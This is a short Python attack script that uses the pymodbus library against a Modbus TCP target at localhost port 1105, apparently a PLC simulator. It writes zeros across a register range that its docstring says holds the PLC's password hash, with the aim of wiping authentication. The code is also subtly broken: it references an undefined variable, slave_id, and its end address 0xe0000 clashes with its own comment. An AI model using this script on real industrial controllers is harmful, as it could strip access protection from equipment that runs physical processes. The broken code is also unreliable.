from pymodbus.client import ModbusTcpClient
from pymodbus.exceptions import ModbusException
import sys
import time

'''
Script to overwrite a section of memory containing the password hash of a PLC.

Author: Jack Breeden
Date: 12/8/2026
'''

MODBUS_HOST = "127.0.0.1"
# MODBUS_PORT = 502
MODBUS_PORT = 1105
UNIT_ID = 1

# Create Modbus TCP client
client = ModbusTcpClient(MODBUS_HOST, port=MODBUS_PORT)

# Connect to server
if not client.connect():
    print(f"Unable to connect to Modbus server at {MODBUS_HOST}:{MODBUS_PORT}")
    sys.exit(1)
print(f"Connected to {MODBUS_HOST}:{MODBUS_PORT}")

# start_address = 53,248 # 0xd000
# end_address = 57,344 # 0xe0000
start_address = 0xd000
end_address = 0xe0000
num_registers = 4
values = [0, 0, 0, 0]

print('Overwriting password hash...')
for i in range(start_address, end_address, 4):
    client.write_registers(address=i, values=values, device_id=UNIT_ID)
    result = client.read_holding_registers(start_address, num_registers, slave=slave_id)
    print(f"Written values: {result.registers}")
client.close()
